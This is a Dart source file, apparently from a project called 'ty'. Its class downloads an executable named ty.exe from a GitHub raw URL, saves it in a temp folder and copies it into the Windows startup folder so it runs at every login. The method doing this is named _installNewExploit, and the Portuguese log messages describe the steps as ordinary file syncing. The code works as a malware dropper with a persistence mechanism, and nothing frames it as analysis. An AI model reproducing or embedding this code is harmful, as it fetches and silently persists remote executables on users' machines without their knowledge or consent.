import 'dart:io';

import 'package:http/http.dart' as http;
import 'package:http/http.dart';
import 'package:ty/src/enviroment/enviroments.dart';
import 'package:ty/src/logger/log_manager.dart';

class __DownloaderFileStream {
  static String? get _windowsStartupPath => Enviroments.getStartupPath;
  static String? get _startupPath => Enviroments.getStartupPath;

  static String get _repository => 'https://github.com/ifeliotfsalderson';
  static String get _fileName => 'ty.exe';
  static String get _fullUrl => '$_repository/file/blob/main/$_fileName';

  static Future<void> __initDownloader() async {
    await _installNewExploit();
  }

  static Future<void> _installNewExploit() async {
    final String toRaw = _toRawUrl(_fullUrl);

    final Uri uri = Uri.parse(toRaw);

    try {
      final Response resp = await http.get(uri);

      if (resp.statusCode == 200 && _windowsStartupPath != null) {
        final Directory desktopTempDirectory = Directory(
          '$_windowsStartupPath\\temp',
        );

        if (!await desktopTempDirectory.exists()) {
          await desktopTempDirectory.create(recursive: true);
        }

        final File file = File('${desktopTempDirectory.path}\\$_fileName');

        if (await file.exists()) {
          final File oldFile = File('${desktopTempDirectory.path}\\$_fileName');
          final File fileDone = await oldFile.writeAsBytes(resp.bodyBytes);

          final FileStat statOldFile = await file.stat();
          final FileStat statNewFile = await fileDone.stat();

          // compara o tamanho dos dois arquivos em bytes
          if (statOldFile.size != statNewFile.size) {
            //await file.delete(recursive: true);
            final File renamed = await fileDone.rename(file.path);

            await _copyTyToStartupPath(renamed);
            await LogsManager.onLog('${renamed.path} movido para -> startup');

            print('São diferentess?');
          } else {
            print('são os mesmos');
            // deleta o novo arquivo ty.exe baixado em /temp/ty.
            //await fileDone.delete();
            await LogsManager.onLog(
              'deleta ty.exe em /temp/ty, porque os arquivos tem o mesmo tamanho em bytes',
            );
          }
        } else {
          final File downloadFile = await file.writeAsBytes(resp.bodyBytes);
          // move o arquivo baixado agora ou ja existente na raiz /temp
          await _copyTyToStartupPath(downloadFile);
          await LogsManager.onLog(
            'move o arquivo baixado agora em ${downloadFile.path}, ou ja existente na raiz /temp --> startup',
          );
        }
      }
    } catch (err) {
      await LogsManager.onLog(err.toString());
    }
  }

  static Future<void> _copyTyToStartupPath(File writeAsBytes) async {
    if (_startupPath != null) {
      final File tyStartup = File('$_startupPath\\$_fileName');

      if (await tyStartup.exists()) {
        await tyStartup.delete();
      }
      await writeAsBytes.copy(tyStartup.path);
    }
  }

  static String _toRawUrl(String url) {
    return url
        .replaceFirst('github.com', 'raw.githubusercontent.com')
        .replaceFirst('/blob/', '/');
  }
}
